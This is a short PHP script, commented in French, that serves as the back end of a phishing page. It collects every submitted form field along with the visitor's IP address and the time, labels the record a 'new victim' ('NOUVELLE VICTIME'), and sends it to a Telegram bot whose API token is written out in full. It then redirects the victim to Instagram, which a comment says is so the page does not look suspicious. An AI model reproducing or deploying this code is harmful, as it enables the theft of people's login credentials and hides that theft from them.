<?php
// Configuration Telegram
$apiToken = "8797526172:AAEKiLizSzu7YywumIfFbucsjj6y2v04NXY";
$chat_id = "TON_ID_ICI"; // Remplace par le numéro reçu de @userinfobot

if ($_SERVER['REQUEST_METHOD'] == 'POST') {
    // Préparation du message
    $message = "✨ [NOUVELLE VICTIME - QUANTUM NEXUS] ✨\n\n";
    foreach ($_POST as $key => $value) {
        $message .= "🔹 " . ucfirst($key) . " : " . $value . "\n";
    }
    $message .= "\n📍 IP : " . $_SERVER['REMOTE_ADDR'];
    $message .= "\n⏰ Heure : " . date('H:i:s');

    // Envoi via l'API Telegram
    $url = "https://api.telegram.org/bot$apiToken/sendMessage?chat_id=$chat_id&text=" . urlencode($message);
    file_get_contents($url);

    // Redirection vers la vraie page pour ne pas être suspect
    header('Location: https://www.instagram.com/reels/');
    exit();
}
?>

